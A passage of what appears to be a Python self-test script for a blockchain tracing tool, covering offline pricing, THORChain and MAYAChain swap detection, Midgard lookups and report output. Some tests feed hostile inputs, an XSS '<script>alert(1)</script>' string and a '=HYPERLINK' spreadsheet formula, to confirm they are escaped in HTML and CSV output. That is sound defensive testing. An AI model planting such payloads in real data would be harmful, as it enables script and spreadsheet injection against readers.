    conn.commit(); conn.close()
    out = table197(held197)
    check("offline with one cached price: it is used, the cache date is given, the others still said",
          CALLS196 == [] and "$20.00" in out and "2 token(s) without a price: not fetched, working offline" in out
          and "prices from local cache, oldest 2026-11-18 " in out, out[-400:])
    chains196.OFFLINE = False
    fresh_process196()
    http196.cache_put(prices196._token_key("eth", f197[0]), {"usd": 2.0})     # within the hour now
    requests196.get = stub196(lambda u, p: llama196({f197[1]: 3.0}))
    out = table197(held197)
    check("online, mixed: one priced from the cache, one from DefiLlama, one DefiLlama has no price",
          "$20.00" in out and "$30.00" in out and "1 token(s) without a price: DefiLlama has no price" in out
          and "Total (priced tokens)" in out and "$54.00" in out, out[-400:])
    fresh_process196()
    out = table197(held197[:2])
    check("every token priced: the total is plain 'Total'", "Total (priced tokens)" not in out and "Total" in out
          and "without a price" not in out, out[-300:])
finally:
    (requests196.get, time196.sleep, mi197, http196.FRESH, chains196.OFFLINE, chains196.FORCE_FRESH,
     prices196.TOKEN_PRICE_CAP) = saved197
    http196.MIN_INTERVAL.clear(); http196.MIN_INTERVAL.update(mi197)
    fresh_process196()

section("198. Offline: report, trace, profile and /api/profile send no price request and say USD is not shown because prices were not fetched (fix-offline-prices 2.3)")
import json as json198
from pathlib import Path as Path198


def no_net198(url, params=None, timeout=None, headers=None):
    CALLS196.append((url, dict(params or {})))
    raise requests196.ConnectionError("selftest: no network")


saved198 = (requests196.get, chains196.OFFLINE, chains196.transfers, chains196.balance, prices196.native_price)
NOTE198 = "USD not shown: prices not fetched (working offline)"
try:
    requests196.get = no_net198
    chains196.OFFLINE = True
    chains196.transfers = report_history
    chains196.balance = lambda a, c="eth", **kw: 1.5
    prices196.native_price = real_price
    conn = http196._db(); conn.execute("DELETE FROM cache WHERE key LIKE 'price:%'"); conn.commit(); conn.close()
    CALLS196.clear(); fresh_process196()
    paths198 = report.generate(SUBJ, "btc", 3, 3, Path198(tempfile.mkdtemp(prefix="cr198-")))
    page198 = paths198["html"].read_text(encoding="utf-8")
    md198 = paths198["md"].read_text(encoding="utf-8")
    j198 = json198.loads(paths198["json"].read_text(encoding="utf-8"))
    check("--offline report: no request to CoinGecko or DefiLlama",
          not any("coingecko" in u or "llama" in u for u, _ in CALLS196), CALLS196)
    check("... the HTML, Markdown and JSON say prices were not fetched",
          NOTE198 in page198 and NOTE198 in md198 and j198.get("price_note") == NOTE198
          and f"prices: {NOTE198}" in j198["errors"], j198.get("errors"))
    check("... and no finding is valued at $0",
          all(f.get("usd_reached") is None for f in j198["key_findings"]) and "$0.00" not in md198)
    fresh_process196()
    tr198 = " ".join(Runner178().invoke(cli178.app, ["--offline", "trace", SUBJ, "--chain", "btc"]).output.split())
    check("--offline trace says USD is not shown", NOTE198 in tr198
          and not any("coingecko" in u for u, _ in CALLS196), tr198[-300:])
    pr198 = " ".join(Runner178().invoke(cli178.app, ["--offline", "profile", SUBJ, "--chain", "btc"]).output.split())
    check("--offline profile says USD is not shown", NOTE198 in pr198
          and not any("coingecko" in u for u, _ in CALLS196), pr198[-300:])
    try:
        from chainrecon import webapp as web198
        j = web198.create_app().test_client().get(f"/api/profile?address={SUBJ}&chain=btc").get_json()
        check("/api/profile offline: balance_usd is null and price_note says why",
              j.get("balance_usd") is None and j.get("price_note") == NOTE198
              and not any("coingecko" in u for u, _ in CALLS196), j)
    except ImportError:
        print("  SKIP  Flask is not installed")
    chains196.OFFLINE = False
    fresh_process196()
    http196.cache_put("price:native:bitcoin", {"usd": 50000.0})
    j = web198.create_app().test_client().get(f"/api/profile?address={SUBJ}&chain=btc").get_json()
    check("online with a cached price: USD shown, no price_note",
          j.get("balance_usd") == 75000.0 and j.get("price_note") is None, j)
finally:
    (requests196.get, chains196.OFFLINE, chains196.transfers, chains196.balance, prices196.native_price) = saved198
    conn = http196._db(); conn.execute("DELETE FROM cache WHERE key LIKE 'price:%'"); conn.commit(); conn.close()
    fresh_process196()

# ---------------------------------------------------------------- add-thorchain-swaps
section("199. THORChain routers: shipped list loads, addresses valid and unique per chain, curated bridge labels with their source (add-thorchain-swaps 1.1)")
import json as json199
from chainrecon import thorchain as tc199
from chainrecon.labels import labels as labels199
doc199 = json199.loads((Path198(tc199.__file__).parent / "labels" / "thorchain_routers.json").read_text(encoding="utf-8"))
r199 = doc199.get("routers") or []
check("thorchain_routers.json has a source, a date and routers for eth",
      (doc199.get("sources") or {}).get("thorchain") and doc199.get("fetched") and any(r["chain"] == "eth" for r in r199), str(doc199)[:200])
check("every router is 0x + 40 lower-case hex, unique per chain",
      all(len(r["address"]) == 42 and r["address"] == r["address"].lower()
          and all(c in "0123456789abcdef" for c in r["address"][2:]) for r in r199)
      and len({(r["chain"], r["address"]) for r in r199}) == len(r199))
ETH_ROUTER = "0xd37bbe5744d730a1d98d8dc97c42f0ca46ad7146"
check("the current Ethereum router is listed and marked current",
      any(r["address"] == ETH_ROUTER and r.get("current") for r in r199) and tc199.is_router(ETH_ROUTER, "eth"))
check("a router is recognised on its own chain only",
      not tc199.is_router(ETH_ROUTER, "polygon") and not tc199.is_router("0x" + "1" * 40, "eth"))
hit199 = labels199.lookup(ETH_ROUTER)
check("labels: the router is a curated bridge label 'THORChain: Router' of entity thorchain, its source named",
      hit199 and hit199["type"] == "bridge" and hit199["name"] == "THORChain: Router"
      and (hit199.get("entity") or {}).get("id") == "thorchain" and "inbound_addresses" in (hit199.get("source") or ""),
      str(hit199)[:200])

section("200. THORChain memos in OP_RETURN marked when a Bitcoin history is read, stored per transaction, found again offline (add-thorchain-swaps 1.2)")
from chainrecon.fetchers import bitcoin as btc200
from chainrecon import store as store200
BTC_ME = "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"
VAULT = "bc1qjkmshg5uld03h0ys32f6h2v2x5f0d25r0cl6sg"
check("fixture addresses are valid Bitcoin addresses", addresses.validate(BTC_ME, "btc")[0] and addresses.validate(VAULT, "btc")[0])


def opret200(text):
    h = text.encode().hex()
    return {"scriptpubkey_type": "op_return", "scriptpubkey_asm": f"OP_RETURN OP_PUSHBYTES_{len(text)} {h}", "value": 0}


def tx200(txid, frm, to, sats, extra=()):
    return {"txid": txid, "status": {"block_time": 1_790_000_000}, "locktime": 0,
            "vin": [{"prevout": {"scriptpubkey_address": frm, "scriptpubkey_type": "v0_p2wpkh", "value": sats + 1000},
                     "sequence": 0xffffffff}],
            "vout": [{"scriptpubkey_address": to, "scriptpubkey_type": "v0_p2wpkh", "value": sats}, *extra]}


DEP_TX, OUT_TX, PLAIN_TX, LOW_TX, ODD_TX = "a1" * 32, "b2" * 32, "c3" * 32, "d4" * 32, "e5" * 32
TXS200 = [tx200(DEP_TX, BTC_ME, VAULT, 5_000_000, [opret200("=:ETH.ETH:0x" + "ab" * 20 + ":0/1/0")]),
          tx200(OUT_TX, VAULT, BTC_ME, 4_000_000, [opret200("OUT:" + "F0" * 32)]),
          tx200(PLAIN_TX, BTC_ME, "bc1qhop" + "0" * 35, 1_000_000, [opret200("hello world")]),
          tx200(LOW_TX, BTC_ME, VAULT, 2_000_000, [opret200("swap:BTC.BTC:" + BTC_ME)]),
          tx200(ODD_TX, VAULT, BTC_ME, 1_500_000, [opret200("REFUND:" + "A1" * 32)])]
check("memo kinds: swap prefixes deposit, OUT/REFUND payout, add-liquidity other, plain text none",
      [tc199.memo_kind(m) for m in ("=:b:x", "SWAP:BTC.BTC:x", "s:e:x", "=<:BTC~BTC:x", "OUT:AB", "REFUND:AB", "+:BTC.BTC", "hello")]
      == ["deposit", "deposit", "deposit", "deposit", "payout", "payout", "other", None])
check("BlockCypher null-data output keeps its text",
      tc199.op_return_text(btc200._bc_out({"script_type": "null-data", "data_string": "=:e:0xabc", "addresses": None}, lambda xs: (xs or [None])[0])) == "=:e:0xabc")
saved200 = (btc200.raw_txs, chains.transfers, chains.OFFLINE)
try:
    btc200.raw_txs = lambda address, max_txs=500, chain="btc": TXS200
    chains.transfers = real_transfers
    rows200 = REAL_UTXO["transfers"](BTC_ME, 1000, chain="btc")
    by200 = {r["hash"]: r.get("thorchain") for r in rows200}
    check("rows of a deposit, a lower-case swap memo, a payout and a refund are marked; an unrelated OP_RETURN is not",
          by200 == {DEP_TX: "deposit", OUT_TX: "payout", PLAIN_TX: None, LOW_TX: "deposit", ODD_TX: "payout"}, str(by200))
    store200.save("btc", BTC_ME, rows200)
    store200.save("btc", BTC_ME, rows200)
    c200 = store200._conn()
    marks200 = c200.execute("SELECT tx_hash, kind FROM thorchain_marks WHERE chain='btc' ORDER BY tx_hash").fetchall()
    c200.close()
    check("marks are stored once per transaction, also after a second save",
          marks200 == sorted([(DEP_TX, "deposit"), (OUT_TX, "payout"), (LOW_TX, "deposit"), (ODD_TX, "payout")]), str(marks200))
    chains.OFFLINE = True
    stored200 = chains.transfers(BTC_ME, "btc")
    kinds200 = {r["hash"]: tc199.row_kind(r, "btc", BTC_ME) for r in stored200}
    check("under --offline the stored rows are recognised from the marks table",
          kinds200.get(DEP_TX) == "deposit" and kinds200.get(OUT_TX) == "payout" and kinds200.get(PLAIN_TX) is None, str(kinds200))
    c200 = store200._conn(); c200.execute("UPDATE fetched SET fetched_at=0 WHERE chain='btc' AND address=?", (BTC_ME,)); c200.commit(); c200.close()
    check("a history stored before marks were kept (fetched_at 0 after the version-16 upgrade) is said as unmarked",
          store200.thorchain_unmarked("btc", BTC_ME) and not store200.thorchain_unmarked("btc", VAULT))
finally:
    btc200.raw_txs, chains.transfers, chains.OFFLINE = saved200

section("201. Midgard: the configured host, its path and query redacted in errors, failures stop further requests, nothing sent offline (add-thorchain-swaps 2.1)")
from chainrecon.fetchers import midgard as mg201, http as http201
import requests as requests201
CALLS201 = []


def net201(url, params=None, timeout=None, headers=None):
    CALLS201.append((url, dict(params or {})))
    raise requests201.ConnectionError(f"selftest: cannot reach {url}?txid={(params or {}).get('txid')}")


saved201 = (requests201.get, os.environ.get("CHAINRECON_MIDGARD_URL"), chains.OFFLINE, time.sleep if 'time' in dir() else None)
import time as time201
real_sleep201 = time201.sleep
try:
    requests201.get = net201
    time201.sleep = lambda s: None
    check("default host is Liquify's gateway", mg201.host() == "gateway.liquify.com")
    os.environ["CHAINRECON_MIDGARD_URL"] = "https://midgard.example/SECRETPATH/v2?key=SECRETQ"
    tc199.reset()
    res201 = tc199.lookup("0x" + "ab" * 32)
    check("a custom Midgard URL replaces the host and a failure says not looked up, without its path or query",
          res201["status"] == "not_looked_up" and "SECRETPATH" not in res201["reason"] and "SECRETQ" not in res201["reason"]
          and CALLS201 and CALLS201[0][0].startswith("https://midgard.example/"), str((res201, CALLS201[:1])))
    n201 = len(CALLS201)
    again201 = tc199.lookup("0x" + "cd" * 32)
    check("after a failure no further Midgard request in the same command",
          len(CALLS201) == n201 and again201["status"] == "not_looked_up" and again201["reason"] == res201["reason"], str(again201))
    del os.environ["CHAINRECON_MIDGARD_URL"]
    tc199.reset(); CALLS201.clear(); chains.OFFLINE = True
    off201 = tc199.lookup("0x" + "ef" * 32)
    check("--offline: nothing sent, the swap said not looked up (offline)",
          not CALLS201 and off201["status"] == "not_looked_up" and off201["reason"] == "offline")
    check("hashes are spelled as Midgard does: upper-case, no 0x",
          tc199.midgard_txid("0xabCD") == "ABCD" and tc199.looks_like_hash("0x" + "a" * 64) and not tc199.looks_like_hash(BTC_ME))
finally:
    requests201.get, chains.OFFLINE = saved201[0], saved201[2]
    time201.sleep = real_sleep201
    if saved201[1] is None:
        os.environ.pop("CHAINRECON_MIDGARD_URL", None)
    else:
        os.environ["CHAINRECON_MIDGARD_URL"] = saved201[1]
    tc199.reset()

section("202. Swap legs from Midgard's shapes: success with affiliate fee, pending, refund, streaming, trade asset, other chain, malformed address (add-thorchain-swaps 2.2)")
EVM_ME = "0x" + "5a" * 20
IN_H, OUT_H = "F0" * 32, "D2" * 32


def act202(status="success", typ="swap", outs=None, memo="=:b:x:0/1/0", stream=False, refund_reason=None, ins=None):
    meta = {"refund": {"memo": memo, "reason": refund_reason}} if typ == "refund" else \
        {"swap": {"memo": memo, "affiliateAddress": "thor1aff", "isStreamingSwap": stream, "affiliateFee": "10"}}
    return {"date": "1795847007000000000", "height": "28862166", "type": typ, "status": status, "pools": ["ETH.ETH", "BTC.BTC"],
            "in": ins if ins is not None else [{"address": EVM_ME, "coins": [{"amount": "1592000000", "asset": "ETH.ETH"}], "txID": IN_H}],
            "out": outs if outs is not None else [], "metadata": meta}


OK202 = act202(outs=[{"address": BTC_ME, "coins": [{"amount": "43816827", "asset": "BTC.BTC"}], "txID": OUT_H, "height": "1"},
                     {"address": "thor1aff", "coins": [{"amount": "100000", "asset": "THOR.RUNE"}], "txID": ""},
                     {"address": "thor1internal", "coins": [{"amount": "5", "asset": "BTC.BTC"}], "txID": ""}])
l202 = tc199.legs(OK202)
check("success: one payout leg on btc with its tx and amount; the affiliate fee kept apart; bookkeeping dropped",
      len(l202["out"]) == 1 and l202["out"][0]["chain"] == "btc" and l202["out"][0]["txid"] == OUT_H
      and abs(l202["out"][0]["amount"] - 0.43816827) < 1e-12 and len(l202["affiliate"]) == 1 and l202["status"] == "success", str(l202)[:300])
t202 = tc199.swap_text(l202)
check("the line reads amount in → amount out to the address on its chain, tx, status",
      t202.startswith("THORChain swap: 15.92 ETH → 0.43816827 BTC to " + BTC_ME + " on btc, tx " + OUT_H[:12]) and t202.endswith("(success)"), t202)
check("a payout on a chain ChainRecon reads gets a trace command",
      tc199.follow_command(l202["out"][0]) == f"chainrecon trace {BTC_ME} --chain btc")
pend202 = tc199.legs(act202(status="pending"))
check("pending: no payout yet, no destination", tc199.swap_text(pend202) == "THORChain swap: 15.92 ETH → no payout yet (pending)")
ref202 = tc199.legs(act202(typ="refund", outs=[{"address": EVM_ME, "coins": [{"amount": "1590000000", "asset": "ETH.ETH"}], "txID": "AB" * 32}],
                           refund_reason="emit asset 1 less than price limit 2"))
check("refund: back to the sender with Midgard's reason quoted",
      tc199.swap_text(ref202) == f'THORChain swap refunded: 15.92 ETH back to {EVM_ME} (reason: "emit asset 1 less than price limit 2")',
      tc199.swap_text(ref202))
st202 = tc199.legs(act202(stream=True, status="pending", outs=[
    {"address": BTC_ME, "coins": [{"amount": "100", "asset": "BTC.BTC"}], "txID": "01" * 32},
    {"address": BTC_ME, "coins": [{"amount": "200", "asset": "BTC.BTC"}], "txID": "02" * 32}]))
check("streaming: payouts so far listed, marked streaming",
      len(st202["out"]) == 2 and "streaming" in tc199.swap_text(st202) and "(pending, streaming)" in tc199.swap_text(st202))
tr202 = tc199.legs(act202(ins=[{"address": "thor1trader", "coins": [{"amount": "1674321723", "asset": "AVAX~AVAX"}], "txID": IN_H}],
                          outs=[{"address": "thor1trader", "coins": [{"amount": "182817", "asset": "BTC~BTC"}], "txID": ""},
                                {"address": "thor1trader", "coins": [{"amount": "182817", "asset": "BTC~BTC"}], "txID": IN_H}]))
check("trade asset: the funds stay on THORChain at the thor1 address, said once, no trace command",
      len(tr202["out"]) == 1 and "stays on THORChain at thor1trader (trade asset)" in tc199.swap_text(tr202)
      and tc199.follow_command(tr202["out"][0]) is None, tc199.swap_text(tr202))
xrp202 = tc199.legs(act202(outs=[{"address": "rNecxocU4AqhGSnjE5x1DieenbxcxQzT56", "coins": [{"amount": "10000000000", "asset": "XRP.XRP"}], "txID": "EE" * 32}]))
check("a payout on XRP names the chain, says ChainRecon does not read it, no command",
      "on XRP (not read by ChainRecon)" in tc199.swap_text(xrp202) and tc199.follow_command(xrp202["out"][0]) is None)
bad202 = tc199.legs(act202(outs=[{"address": "bc1q<script>alert(1)</script>", "coins": [{"amount": "1", "asset": "BTC.BTC"}], "txID": "EF" * 32}],
                           memo="=" + "x" * 500))
check("a malformed destination gets no command; the memo is cut to 200 characters",
      tc199.follow_command(bad202["out"][0]) is None and len(bad202["memo"]) == 200)
check("overall status: pending while any action is, refund when one refunded",
      tc199.overall_status([OK202, act202(status="pending")]) == "pending"
      and tc199.overall_status([OK202, act202(typ="refund")]) == "refund" and tc199.overall_status([OK202]) == "success")

section("203. Swaps stored and capped: both hashes keyed, finished never asked again, pending after 10 minutes, --fresh, the cap said (add-thorchain-swaps 2.3)")
ASKED203 = []
real_by_txid203 = mg201.actions_by_txid
ANSWERS203 = {IN_H: [OK202], OUT_H: [OK202], "AA" * 32: [act202(status="pending", ins=[{"address": EVM_ME, "coins": [{"amount": "1", "asset": "ETH.ETH"}], "txID": "AA" * 32}])]}


def by_txid203(txid, protocol="thorchain"):
    if protocol != "thorchain":
        return []                     # MAYAChain knows none of these THORChain fixtures
    ASKED203.append(txid)
    return ANSWERS203.get(txid, [])


try:
    mg201.actions_by_txid = by_txid203
    conn203 = store200._conn(); conn203.execute("DELETE FROM thorchain_swaps"); conn203.commit(); conn203.close()
    tc199.reset()
    a203 = tc199.lookup("0x" + IN_H.lower())
    b203 = tc199.lookup(OUT_H)
    check("one request for a swap; its payout hash then answers from the table",
          ASKED203 == [IN_H] and a203["status"] == "found" and b203["status"] == "found" and b203["reason"] == "stored", str(ASKED203))
    tc199.reset(); ASKED203.clear()
    tc199.lookup(IN_H)
    check("a second command asks nothing for a finished swap", ASKED203 == [])
    tc199.lookup("AA" * 32); tc199.lookup("AA" * 32)
    check("a pending swap is asked once, then served from the table within 10 minutes", ASKED203 == ["AA" * 32], str(ASKED203))
    conn203 = store200._conn(); conn203.execute("UPDATE thorchain_swaps SET fetched_at=fetched_at-601 WHERE txid=?", ("AA" * 32,)); conn203.commit(); conn203.close()
    tc199.lookup("AA" * 32)
    check("... and asked again after 10 minutes", ASKED203 == ["AA" * 32] * 2, str(ASKED203))
    none203 = tc199.lookup("99" * 32)
    check("no record: said as Midgard having none, not stored", none203["status"] == "none" and store200.swap_get("99" * 32) is None)
    real_ff203 = chains.FORCE_FRESH
    chains.FORCE_FRESH = True; ASKED203.clear()
    tc199.lookup(IN_H)
    chains.FORCE_FRESH = real_ff203
    check("--fresh asks again", ASKED203 == [IN_H])
    tc199.reset(cap=2); ASKED203.clear()
    got203 = [tc199.lookup(f"{i:064x}") for i in range(1, 5)]
    check("past the cap a swap is not looked up, with the cap and the option named; the count kept",
          len(ASKED203) == 2 and got203[2]["reason"] == "cap 2 reached; --max-swaps" and tc199.unasked() == 2, str(got203[2]))
    check("a payload over 64 KB is refused, nothing stored",
          not store200.swap_put(["BIG"], "success", [{"memo": "x" * 70000}]) and store200.swap_get("BIG") is None)
finally:
    mg201.actions_by_txid = real_by_txid203
    tc199.reset()

section("204. trace and report: a router deposit shows the swap and the command to go on; a BTC payout shows its source; links have no label and no risk (add-thorchain-swaps 3.1)")
from chainrecon import trace as trace204, report as report204, investigate as inv204
ROWS204 = {"eth": [{"from": EVM_ME, "to": ETH_ROUTER, "value": 15.92, "timestamp": 1_795_847_000, "hash": "0x" + IN_H.lower(), "symbol": "ETH"},
                   {"from": EVM_ME, "to": "0x" + "77" * 20, "value": 1.0, "timestamp": 1_795_846_000, "hash": "0x" + "77" * 32, "symbol": "ETH"}],
           "btc": [{"from": VAULT, "to": BTC_ME, "value": 0.43816827, "timestamp": 1_795_848_000, "hash": OUT_H.lower(), "symbol": "BTC", "thorchain": "payout"}]}


def hist204(addr, chain="eth", limit=1000, asset=None, **kw):
    if asset:
        return []
    return [r for r in ROWS204.get(chain, []) if addr in (r["from"], r["to"])]


saved204 = (chains.transfers, prices.native_price, mg201.actions_by_txid)
try:
    chains.transfers, prices.native_price = hist204, (lambda c="eth": None)
    mg201.actions_by_txid = by_txid203
    conn204 = store200._conn(); conn204.execute("DELETE FROM thorchain_swaps"); conn204.commit(); conn204.close()
    tc199.reset(); ASKED203.clear()
    tree204, f204 = trace204.build(EVM_ME, "eth", 3, 3)
    text204 = report204._tree_text(tree204)
    check("the edge into the router shows the swap line and the command to continue on Bitcoin",
          "THORChain swap: 15.92 ETH → 0.43816827 BTC to " + BTC_ME in text204
          and f"continue there: chainrecon trace {BTC_ME} --chain btc" in text204, text204)
    check("the router node is not expanded as a generic bridge, and Midgard was asked only the deposit's hash",
          "THORChain router" in text204 and "crosschain" not in text204 and ASKED203 == [IN_H], str(ASKED203))
    links204 = [f for f in f204 if f.get("kind") == "link"]
    check("one finding of kind link, method thorchain-midgard, risk 0, no label set on either address",
          len(links204) == 1 and links204[0]["method"] == "thorchain-midgard" and links204[0]["risk"] == 0
          and labels199.lookup(BTC_ME) is None, str(links204)[:300])
    tc199.reset()
    treein204, _ = trace204.build(BTC_ME, "btc", 2, 3, direction="in")
    from rich.console import Console as Console204
    con204 = Console204(record=True, width=400)
    con204.print(treein204)
    textin204 = " ".join(con204.export_text().split())
    check("--direction in on Bitcoin: the payout edge shows where the swap came from; the vault is not followed",
          f"came from a THORChain swap: 15.92 ETH from {EVM_ME} on eth" in textin204 and "THORChain vault — not followed" in textin204, textin204)
    tc199.reset()
    d204, _raw, _dig = report204.build(EVM_ME, "eth", 3, 3)
    check("report JSON: cross_chain_links holds the link; key_findings has no link finding",
          len(d204["cross_chain_links"]) == 1 and d204["cross_chain_links"][0]["kind"] == "link"
          and not any(f.get("kind") == "link" for f in d204["key_findings"]), str(d204["cross_chain_links"])[:200])
    html204 = report204.render_html(d204, _raw, _dig, "x.json")
    check("the case HTML has a Cross-chain links section naming THORChain's record and the trace command",
          "<h2>Cross-chain links</h2>" in html204 and "own record of each swap" in html204
          and f"chainrecon trace {BTC_ME} --chain btc" in html204)
    tc199.reset()
    r204 = inv204.analyse(EVM_ME, "eth", None, 3, 3)
    g204 = inv204.build_guidance(r204)
    check("investigate keeps the link apart and says the trail continues on the other chain",
          r204["links"] and "swapped through THORChain" in g204["headline"]
          and any(f"chainrecon trace {BTC_ME} --chain btc" in s["body"] for s in g204["steps"]), g204["headline"])
finally:
    chains.transfers, prices.native_price, mg201.actions_by_txid = saved204
    tc199.reset()

section("205. crosschain lists THORChain swaps first; `thorchain` takes a hash or an address, says the address is sent, pages capped (add-thorchain-swaps 3.2)")
from typer.testing import CliRunner as Runner205
import chainrecon.cli as cli205
ADDR_ASKED205 = []


def by_addr205(address, pages, protocol="thorchain"):
    ADDR_ASKED205.append((address, pages))
    return {"actions": [OK202, act202(status="pending")], "more": True}


saved205 = (chains.transfers, prices.native_price, mg201.actions_by_txid, mg201.actions_by_address)
try:
    chains.transfers, prices.native_price = hist204, (lambda c="eth": None)
    mg201.actions_by_txid, mg201.actions_by_address = by_txid203, by_addr205
    out205 = " ".join(Runner205().invoke(cli205.app, ["crosschain", BTC_ME, "--chain", "btc"]).output.split())
    check("crosschain on Bitcoin lists the THORChain swap with its source", "Cross-chain swaps" in out205
          and "came from a THORChain swap" in out205, out205[:400])
    h205 = Runner205().invoke(cli205.app, ["thorchain", "0x" + IN_H.lower()])
    o205 = " ".join(h205.output.split())
    check("thorchain HASH: only the hash, the swap and the command", "about this transaction hash" in o205
          and f"chainrecon trace {BTC_ME} --chain btc" in o205 and not ADDR_ASKED205, o205[:300])
    a205 = " ".join(Runner205().invoke(cli205.app, ["thorchain", BTC_ME, "--pages", "2"]).output.split())
    check("thorchain ADDRESS: says the address is sent, lists swaps, says more exist",
          "the address is sent to that host" in a205 and "More swaps exist" in a205 and ADDR_ASKED205 == [(BTC_ME, 2)], a205[:400])
    j205 = json198.loads(Runner205().invoke(cli205.app, ["thorchain", BTC_ME, "--json"]).output)
    check("--json: query, host, more and swaps", j205["query"] == "address" and j205["more"] is True
          and len(j205["swaps"]) == 2 and j205["swaps"][0]["out"][0]["chain"] == "btc", str(j205)[:200])
    bad205 = Runner205().invoke(cli205.app, ["thorchain", BTC_ME, "--pages", "21"])
    check("--pages above 20 is refused", bad205.exit_code != 0)
    ADDR_ASKED205.clear()
    off205 = " ".join(Runner205().invoke(cli205.app, ["--offline", "thorchain", BTC_ME]).output.split())
    check("thorchain ADDRESS --offline asks nothing and says so", not ADDR_ASKED205 and "working offline" in off205, off205)
    cap205 = Runner205().invoke(cli205.app, ["trace", EVM_ME, "--max-swaps", "201"])
    check("--max-swaps above 200 is refused", cap205.exit_code != 0)
finally:
    chains.transfers, prices.native_price, mg201.actions_by_txid, mg201.actions_by_address = saved205
    tc199.reset()

section("206. Untrusted Midgard text stays inert in the case file and the CSV export (add-thorchain-swaps 3.3)")
from chainrecon import untrusted as untrusted206
hostile206 = tc199.legs(act202(typ="refund", outs=[{"address": EVM_ME, "coins": [{"amount": "1", "asset": "ETH.ETH"}], "txID": "AB" * 32}],
                               refund_reason="=HYPERLINK(\"http://x\")<script>alert(1)</script>", memo="=<script>alert(1)</script>"))
f206 = {"kind": "link", "method": "thorchain-midgard", "address": EVM_ME, "chain": "eth", "tx": "0x" + "ab" * 32,
        "direction": "deposit", "looked_up": "found", "reason": "midgard", "swaps": [hostile206], "follow": [],
        "source": "THORChain's own record of the swap, read from Midgard (gateway.liquify.com)"}
html206 = report204.render_html({**d204, "cross_chain_links": [f206]}, _raw, _dig, "x.json")
check("a hostile refund reason and memo are escaped in the case HTML",
      "<script>alert(1)" not in html206 and "&lt;script&gt;alert(1)" in html206)
check("a reason starting with = becomes an inert CSV cell", untrusted206.csv(hostile206["reason"]).startswith("'="))

# ---------------------------------------------------------------- add-mayachain-swaps
section("207. MAYAChain routers: every entry names its protocol, MAYAChain's ETH and Arbitrum routers listed, curated labels of entity mayaprotocol (add-mayachain-swaps 1.1)")
MAYA_ETH = "0xe3985e6b61b814f7cdb188766562ba71b446b46d"
MAYA_ARB = "0x700e97ef07219440487840dc472e7120a7ff11f4"
check("every router entry names thorchain or mayachain; the file has a source per protocol",
      all(r.get("protocol") in ("thorchain", "mayachain") for r in r199)
      and set((doc199.get("sources") or {})) == {"thorchain", "mayachain"}, str([r.get("protocol") for r in r199]))
check("MAYAChain's current ETH and Arbitrum routers are listed and known as MAYAChain's",
      any(r["address"] == MAYA_ETH and r["chain"] == "eth" and r.get("current") for r in r199)
      and tc199.router_protocol(MAYA_ETH, "eth") == "mayachain" and tc199.router_protocol(MAYA_ARB, "arbitrum") == "mayachain"
      and tc199.router_protocol(ETH_ROUTER, "eth") == "thorchain" and tc199.router_protocol(MAYA_ARB, "eth") is None)
check("routers() filters by protocol", MAYA_ETH in tc199.routers("eth", "mayachain")
      and MAYA_ETH not in tc199.routers("eth", "thorchain") and ETH_ROUTER in tc199.routers("eth"))
hit207 = labels199.lookup(MAYA_ETH)
check("labels: 'MAYAChain: Router', a curated bridge of entity mayaprotocol, its source naming MAYAChain's node",
      hit207 and hit207["type"] == "bridge" and hit207["name"] == "MAYAChain: Router"
      and (hit207.get("entity") or {}).get("id") == "mayaprotocol" and "mayanode.mayachain.info" in (hit207.get("source") or ""),
      str(hit207)[:300])
ARB_ME = "0x" + "6b" * 20
check("an Arbitrum row to MAYAChain's router is a deposit, from it a payout; its protocol is MAYAChain",
      tc199.row_kind({"from": ARB_ME, "to": MAYA_ARB}, "arbitrum", ARB_ME) == "deposit"
      and tc199.row_kind({"from": MAYA_ARB, "to": ARB_ME}, "arbitrum", ARB_ME) == "payout"
      and tc199.row_protocol({"from": ARB_ME, "to": MAYA_ARB}, "arbitrum", "deposit") == "mayachain"
      and tc199.row_protocol({"from": VAULT, "to": BTC_ME}, "btc", "payout") is None)

section("208. Which Midgard is asked: a router's protocol only; a memo THORChain first, MAYAChain only on no record; failures do not fall through; per-host stop; one lookup per transaction (add-mayachain-swaps 2.1)")
M_IN, M_OUT = "94" * 32, "9C" * 32
EVM_DEST = "0x" + "5b" * 20


def mact208(ins=None, outs=None, status="success", typ="swap", memo="=:e:" + "0x" + "5b" * 20 + ":0/1/1:ej:75", reason=None):
    meta = {"refund": {"memo": memo, "reason": reason, "affiliateAddress": ""}} if typ == "refund" else \
        {"swap": {"memo": memo, "affiliateAddress": "ej", "affiliateFee": "75", "isStreamingSwap": True}}
    return {"date": "1795850247497419534", "height": "19469297", "type": typ, "status": status, "pools": ["BTC.BTC", "ETH.ETH"],
            "in": ins if ins is not None else [{"address": BTC_ME, "coins": [{"amount": "167060", "asset": "BTC.BTC"}], "txID": M_IN}],
            "out": outs if outs is not None else
            [{"address": "maya1kp68vjldscfw5ke6gktyaufkvq8gzh2ky76sjr", "affiliate": True,
              "coins": [{"amount": "89089824431", "asset": "MAYA.CACAO"}], "height": "19469290", "txID": ""},
             {"address": EVM_DEST, "coins": [{"amount": "5953971", "asset": "ETH.ETH"}], "height": "19469297", "txID": M_OUT}],
            "metadata": meta}


MOK208 = mact208()
ASK208 = []
FAIL208 = {}
TC_ANS208 = {IN_H: [OK202], OUT_H: [OK202]}
MAYA_ANS208 = {M_IN: [MOK208], M_OUT: [MOK208]}


def by_txid208(txid, protocol="thorchain"):
    ASK208.append((protocol, txid))
    if protocol in FAIL208:
        raise mg201.MidgardError(FAIL208[protocol])
    return (MAYA_ANS208 if protocol == "mayachain" else TC_ANS208).get(txid, [])


def clear208():
    c = store200._conn(); c.execute("DELETE FROM thorchain_swaps"); c.commit(); c.close()
    ASK208.clear(); FAIL208.clear(); tc199.reset()


real_by_txid208 = mg201.actions_by_txid
try:
    mg201.actions_by_txid = by_txid208
    clear208()
    r208 = tc199.lookup("0x" + M_IN.lower(), "mayachain")
    check("a MAYAChain router's deposit is asked of MAYAChain's Midgard only",
          ASK208 == [("mayachain", M_IN)] and r208["status"] == "found" and r208["protocol"] == "mayachain"
          and r208["host"] == "midgard.mayachain.info", str((ASK208, r208.get("reason"))))
    clear208()
    u208 = tc199.lookup(M_OUT.lower())
    check("a memo hash unknown to THORChain is asked of MAYAChain next and shown as MAYAChain's record",
          ASK208 == [("thorchain", M_OUT), ("mayachain", M_OUT)] and u208["status"] == "found"
          and u208["protocol"] == "mayachain" and u208["swaps"][0]["protocol"] == "mayachain", str(ASK208))
    st208 = store200.swap_get(M_IN)
